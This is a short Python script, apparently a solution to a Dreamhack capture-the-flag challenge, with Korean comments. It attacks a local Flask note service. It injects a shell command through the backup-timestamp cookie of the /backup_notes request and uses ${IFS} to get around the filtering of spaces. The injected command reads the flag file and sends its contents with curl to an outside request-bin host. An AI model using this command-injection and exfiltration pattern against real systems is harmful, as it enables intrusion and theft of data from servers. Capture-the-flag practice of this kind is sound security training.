import requests
import time

TARGET = "http://localhost:8080"
BIN = 'https://yadlmlu.request.dreamhack.games'

test_tims_stamp = time.time()
print(test_tims_stamp)

# ▶ 바뀐 곳: 공백 대신 ${IFS} 사용 (쿠키에 공백이 있으면 Flask가 버림)
#   ⚠️ f-string 안에서는 { } 가 파이썬 문법이라서 ${{IFS}} 처럼 두 번 써야 진짜 ${IFS}가 돼요
exploit = f'&&curl${{IFS}}-g${{IFS}}{BIN}/?c=$(cat${{IFS}}flag)'
print(exploit)   # ▶ 확인용: 여기서 ${IFS}로 보이면 OK

# # ▶ 서버가 재시작되면 노트가 0개라 404 → 매번 먼저 만들어 두기
# res = requests.post(TARGET + '/create_note', data={'content': 'test'}, timeout=10)
# print(res.status_code)

# ▶ Cookie 헤더를 직접 써서 글자 그대로 보내기
res = requests.post(TARGET + '/backup_notes', headers={'Cookie': f'backup-timestamp={test_tims_stamp}{exploit}'}, timeout=10)
print(res.status_code)